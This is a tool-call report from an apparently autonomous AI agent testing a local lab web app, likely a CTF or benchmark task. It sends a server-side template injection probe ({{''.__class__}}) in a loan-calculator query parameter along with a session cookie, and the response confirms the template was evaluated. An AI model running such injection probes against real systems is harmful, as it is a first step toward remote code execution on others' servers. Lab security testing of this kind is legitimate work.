# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: ssti_class_access
- **Call ID**: 3JXau4BaeBqBB6o0oCdjONdng0g

## Parameters

Parameter generation took **6.39s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "ssti_class_access",
  "params": {
    "url": "http://127.0.0.1:32785/total_loan_payments",
    "method": "GET",
    "query-params": "principal={{''.__class__}}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc",
    "https": "auto",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10
  },
  "call_expectations": "~3s, expect loan_principal field to show <class 'str'> confirming attribute access works; if 400 or raw template text returned then quotes/filter block"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc'
https: auto
method: GET
query-params: principal={{''.__class__}}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32785/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32785/total_loan_payments)
[info] request packet (322 bytes):
GET /total_loan_payments?principal=%7B%7B%27%27.__class__%7D%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc


[info] remote 127.0.0.1:32785 is open
[info] dns: 80ns, connect: 158.639µs, server: 7.760025ms, total: 8.358633ms
[info] response: HTTP/1.1 200 OK (body size: 158)
[info] request packet [size:322] saved to /home/djx/yakit-projects/temp/http-request-1987586007.txt
[info] response packet [size:401] saved to /home/djx/yakit-projects/temp/http-response-3972101632.txt
[info] response packet (401 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 09:28:16 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 158


        { "loan_principal": "&lt;class &#39;str&#39;&gt;" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
